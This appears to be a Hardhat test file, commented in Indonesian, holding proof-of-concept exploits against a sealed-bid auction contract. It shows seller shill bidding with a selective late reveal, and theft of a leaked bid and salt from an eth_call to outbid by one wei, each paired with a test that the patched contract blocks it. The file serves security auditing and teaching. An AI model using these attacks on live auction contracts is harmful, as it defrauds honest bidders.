// PoC pembelajaran. Jalankan: npx hardhat test test/poc/poc.test.cjs
// "Vulnerable" = salinan kontrak asli; "fixed" = kontrak yang sudah dipatch.
const { expect } = require("chai");
const { ethers } = require("hardhat");

const coder = ethers.AbiCoder.defaultAbiCoder();
async function commitHash(c, id, bidder, value, salt) {
  const { chainId } = await ethers.provider.getNetwork();
  return ethers.keccak256(coder.encode(
    ["uint256", "address", "uint256", "string", "uint256", "address"],
    [id, bidder, value, salt, chainId, await c.getAddress()]));
}
async function moveTo(t) {
  await ethers.provider.send("evm_setNextBlockTimestamp", [Number(t)]);
  await ethers.provider.send("evm_mine", []);
}
async function setup(name) {
  const [admin, seller, alice, eve] = await ethers.getSigners();
  const c = await (await ethers.getContractFactory(name)).deploy();
  await c.waitForDeployment();
  await c.grantRole(await c.SELLER_ROLE(), seller.address);
  for (const s of [seller, alice, eve]) await c.connect(s).registerAsBidder();
  const now = (await ethers.provider.getBlock("latest")).timestamp;
  const startAt = now + 65;
  await c.connect(seller).createAuction("Camera", "", ethers.parseEther("0.5"), startAt, 60, 60);
  return { c, seller, alice, eve, startAt, commitEnd: startAt + 60, revealEnd: startAt + 120 };
}
const eth = (x) => ethers.parseEther(x);

describe("PoC 1 - seller ikut bid di lelangnya sendiri (shill bidding)", () => {
  it("VULNERABLE: seller menunggu alice reveal, lalu merebut lelang dengan bid miliknya", async () => {
    const { c, seller, alice, startAt, commitEnd, revealEnd } = await setup("BlockBidAuctionVulnerable");
    await moveTo(startAt);
    await c.connect(alice).commitBid(1, await commitHash(c, 1, alice.address, eth("1"), "a"), { value: eth("1") });
    // Seller commit "bid cadangan" sebelum tahu bid siapa pun.
    await c.connect(seller).commitBid(1, await commitHash(c, 1, seller.address, eth("1.5"), "s"), { value: eth("1.5") });
    await moveTo(commitEnd);
    await c.connect(alice).revealBid(1, eth("1"), "a");   // bid alice kini PUBLIK di chain
    // Seller melihatnya. Kalau 1.5 > bid tertinggi -> reveal di detik terakhir. Kalau tidak -> diam (deposit
    // yang hangus masuk ke seller sendiri, jadi rugi 0). Seller punya "opsi gratis" setelah melihat semua bid.
    await moveTo(revealEnd - 5);
    await c.connect(seller).revealBid(1, eth("1.5"), "s");
    await moveTo(revealEnd);
    await c.finalizeAuction(1);
    expect((await c.getAuction(1)).highestBidder).to.equal(seller.address); // alice kalah tanpa bisa berbuat apa-apa
  });

  it("FIXED: commitBid milik seller ditolak", async () => {
    const { c, seller, startAt } = await setup("BlockBidAuction");
    await moveTo(startAt);
    const h = await commitHash(c, 1, seller.address, eth("1.5"), "s");
    await expect(c.connect(seller).commitBid(1, h, { value: eth("1.5") })).to.be.revertedWith("Seller cannot bid");
  });
});

describe("PoC 2 - getCommitHash membocorkan bid + salt lewat RPC", () => {
  it("VULNERABLE: calldata eth_call berisi bid & salt plaintext, eve mengalahkan alice dengan +1 wei", async () => {
    const { c, alice, eve, startAt, commitEnd, revealEnd } = await setup("BlockBidAuctionVulnerable");
    await moveTo(startAt);
    // Frontend lama memanggil view function ini -> dikirim ke RPC node sebagai eth_call.
    const req = await c.getCommitHash.populateTransaction(1, alice.address, eth("1"), "rahasia-alice");
    // Pihak ketiga yang bisa melihat request itu (RPC provider, proxy, log) tinggal decode:
    const leaked = c.interface.decodeFunctionData("getCommitHash", req.data);
    expect(leaked[2]).to.equal(eth("1"));
    expect(leaked[3]).to.equal("rahasia-alice");
    await c.connect(alice).commitBid(1, await c.getCommitHash(1, alice.address, eth("1"), "rahasia-alice"), { value: eth("1") });
    const eveBid = leaked[2] + 1n;   // eve memakai nilai yang bocor
    await c.connect(eve).commitBid(1, await commitHash(c, 1, eve.address, eveBid, "e"), { value: eveBid });
    await moveTo(commitEnd);
    await c.connect(alice).revealBid(1, eth("1"), "rahasia-alice");
    await c.connect(eve).revealBid(1, eveBid, "e");
    await moveTo(revealEnd);
    await c.finalizeAuction(1);
    expect((await c.getAuction(1)).highestBidder).to.equal(eve.address); // sealed-bid jadi tidak "sealed"
  });

  it("FIXED: fungsi sudah dihapus; hash dihitung lokal dan tetap valid saat reveal", async () => {
    const { c, alice, startAt, commitEnd, revealEnd } = await setup("BlockBidAuction");
    expect(c.interface.hasFunction("getCommitHash")).to.equal(false);
    await moveTo(startAt);
    await c.connect(alice).commitBid(1, await commitHash(c, 1, alice.address, eth("1"), "a"), { value: eth("1") });
    await moveTo(commitEnd);
    await c.connect(alice).revealBid(1, eth("1"), "a");
    await moveTo(revealEnd);
    await c.finalizeAuction(1);
    expect((await c.getAuction(1)).highestBidder).to.equal(alice.address);
  });
});
